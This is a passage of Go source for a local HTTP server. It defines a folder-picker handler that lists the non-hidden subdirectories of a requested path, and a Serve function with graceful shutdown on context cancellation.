// ---- folder picker ----

// listDir lists subdirectories so the UI can pick a project folder. It only
// answers on loopback (see localOnly) and lists names, never file contents.
func (s *Server) listDir(w http.ResponseWriter, r *http.Request) {
	dir := r.URL.Query().Get("path")
	if dir == "" {
		dir, _ = os.UserHomeDir()
	}
	dir = filepath.Clean(dir)
	entries, err := os.ReadDir(dir)
	if err != nil {
		fail(w, 400, err)
		return
	}
	dirs := []string{}
	for _, e := range entries {
		if e.IsDir() && !strings.HasPrefix(e.Name(), ".") {
			dirs = append(dirs, e.Name())
		}
	}
	writeJSON(w, map[string]any{"path": dir, "parent": filepath.Dir(dir), "dirs": dirs, "sep": string(filepath.Separator)})
}

// Serve runs the server until ctx ends.
func Serve(ctx context.Context, addr string, h http.Handler) error {
	srv := &http.Server{Addr: addr, Handler: h, ReadHeaderTimeout: 10 * time.Second}
	go func() {
		<-ctx.Done()
		sh, cancel := context.WithTimeout(context.Background(), 3*time.Second)
		defer cancel()
		_ = srv.Shutdown(sh)
	}()
	err := srv.ListenAndServe()
	if errors.Is(err, http.ErrServerClosed) {
		return nil
	}
	return err
}
